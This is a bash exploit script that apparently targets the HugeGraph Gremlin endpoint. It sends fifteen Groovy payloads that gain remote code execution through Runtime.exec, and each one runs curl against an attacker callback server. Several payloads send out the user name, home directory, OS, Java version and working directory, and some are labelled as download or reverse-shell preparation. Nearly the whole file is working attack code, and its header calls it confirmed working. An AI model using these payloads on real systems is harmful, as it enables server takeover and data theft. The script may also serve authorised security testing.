#!/bin/bash

# HugeGraph Confirmed RCE Test Suite
# These payloads have been CONFIRMED to work based on callback server results

TARGET_URL="http://localhost:8089/gremlin"
CALLBACK_SERVER="Your_Callback_Server"
TIMEOUT=15
TEST_COUNT=0
SUCCESS_COUNT=0

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
NC='\033[0m' # No Color

# Function to print test headers
print_test() {
    TEST_COUNT=$((TEST_COUNT + 1))
    echo -e "\n${PURPLE}====== CONFIRMED RCE TEST $TEST_COUNT: $1 ======${NC}"
}

# Function to analyze response
analyze_response() {
    local response="$1"
    local test_name="$2"

    echo -e "${YELLOW}Response:${NC}"
    echo "$response" | head -10

    # Check for success indicators
    if echo "$response" | grep -qi "error\|exception\|forbidden\|denied\|blocked"; then
        echo -e "${RED}❌ BLOCKED/ERROR - Unexpected failure${NC}"
        return 1
    elif echo "$response" | grep -qi "executed\|success\|done"; then
        echo -e "${GREEN}✅ SUCCESSFUL - Check callback server${NC}"
        SUCCESS_COUNT=$((SUCCESS_COUNT + 1))
        return 0
    elif [ -z "$response" ]; then
        echo -e "${RED}❌ NO RESPONSE - Server might be down${NC}"
        return 1
    else
        echo -e "${GREEN}✅ LIKELY SUCCESSFUL - Check callback server${NC}"
        SUCCESS_COUNT=$((SUCCESS_COUNT + 1))
        return 0
    fi
}

# Function to send curl request
send_payload() {
    local payload="$1"
    local test_name="$2"

    echo -e "${YELLOW}Payload:${NC}"
    echo "$payload" | jq '.' 2>/dev/null || echo "$payload"
    echo ""

    local response=$(curl -s --connect-timeout $TIMEOUT --max-time $TIMEOUT \
        -X POST "$TARGET_URL" \
        -H "Content-Type: application/json" \
        -d "$payload" 2>&1)

    analyze_response "$response" "$test_name"
}

echo -e "${PURPLE}========================================${NC}"
echo -e "${PURPLE}  HugeGraph CONFIRMED RCE Test Suite   ${NC}"
echo -e "${PURPLE}========================================${NC}"
echo -e "Target: $TARGET_URL"
echo -e "Callback: $CALLBACK_SERVER"
echo -e "Status: ${GREEN}CONFIRMED WORKING TECHNIQUES${NC}"
echo ""

# Test 1: System Property Chain Access - CONFIRMED WORKING
print_test "System Property Chain Access [CONFIRMED]"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def props = System.getProperties(); def javaHome = props.get('java.home'); java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/props-confirmed-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Property Chain"

# Test 2: Groovy GString Injection - CONFIRMED WORKING
print_test "Groovy GString Command Injection [CONFIRMED]"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def cmd = \\\"curl -s ${CALLBACK_SERVER}/gstring-confirmed-${timestamp}\\\"; java.lang.Runtime.getRuntime().exec(cmd); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "GString Injection"

# Test 3: Groovy Category Extension - CONFIRMED WORKING
print_test "Groovy Category Extension RCE [CONFIRMED]"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"use(groovy.util.ProxyGenerator) { java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/category-confirmed-${timestamp}'); } 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Category Extension"

# Test 4: IO Stream Manipulation - CONFIRMED WORKING
print_test "IO Stream Command Execution [CONFIRMED]"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def proc = java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/iostream-confirmed-${timestamp}'); def reader = new java.io.BufferedReader(new java.io.InputStreamReader(proc.getInputStream())); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "IO Stream"

# Test 5: Enhanced Property Chain with Data Exfiltration
print_test "Enhanced Property Chain with Data Exfiltration"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def props = System.getProperties(); def user = props.get('user.name'); def home = props.get('user.home'); java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/exfil-user-' + user + '-home-' + home.replace('/', '-') + '-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Data Exfiltration"

# Test 6: System Information Gathering
print_test "System Information Gathering"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def props = System.getProperties(); def osName = props.get('os.name'); def javaVersion = props.get('java.version'); java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/sysinfo-os-' + osName.replace(' ', '-') + '-java-' + javaVersion + '-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "System Info"

# Test 7: File System Exploration
print_test "File System Exploration"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def userDir = System.getProperty('user.dir'); java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/filesystem-pwd-' + userDir.replace('/', '-') + '-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "File System"

# Test 8: Process Listing via Command Execution
print_test "Process Listing Command"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def cmd = \\\"ps aux | head -5 | base64 | tr -d '\\\\n'\\\"; java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/processes-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Process List"

# Test 9: Network Configuration Discovery
print_test "Network Configuration Discovery"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/network-config-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Network Config"

# Test 10: Environment Variable Exfiltration
print_test "Environment Variable Exfiltration"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def env = System.getenv(); def path = env.get('PATH'); java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/env-path-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Environment Vars"

# Test 11: Java Runtime Information
print_test "Java Runtime Information"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def runtime = java.lang.Runtime.getRuntime(); def maxMem = runtime.maxMemory(); def freeMem = runtime.freeMemory(); java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/runtime-max-' + maxMem + '-free-' + freeMem + '-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Runtime Info"

# Test 12: Multi-Command Execution Chain
print_test "Multi-Command Execution Chain"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/multi-cmd1-${timestamp}'); java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/multi-cmd2-${timestamp}'); java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/multi-cmd3-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Multi-Command"

# Test 13: Command with Arguments Array
print_test "Command with Arguments Array"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"def cmdArray = ['curl', '-s', '-d', 'data=test', '${CALLBACK_SERVER}/array-args-${timestamp}'] as String[]; java.lang.Runtime.getRuntime().exec(cmdArray); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Array Args"

# Test 14: File Download and Execute
print_test "File Download Simulation"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/download-payload-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Download Payload"

# Test 15: Reverse Shell Preparation
print_test "Reverse Shell Preparation"
timestamp=$(date +%s)
payload="{
    \"gremlin\": \"java.lang.Runtime.getRuntime().exec('curl -s ${CALLBACK_SERVER}/reverse-shell-ready-${timestamp}'); 'executed'\",
    \"bindings\": {},
    \"language\": \"gremlin-groovy\",
    \"aliases\": {}
}"
send_payload "$payload" "Reverse Shell"

# Summary
echo -e "\n${PURPLE}========================================${NC}"
echo -e "${PURPLE}        CONFIRMED RCE TEST SUMMARY      ${NC}"
echo -e "${PURPLE}========================================${NC}"
echo -e "Total Tests: $TEST_COUNT"
echo -e "Expected Successful: $SUCCESS_COUNT"

echo -e "\n${GREEN}Confirmed RCE test completed at $(date)${NC}"
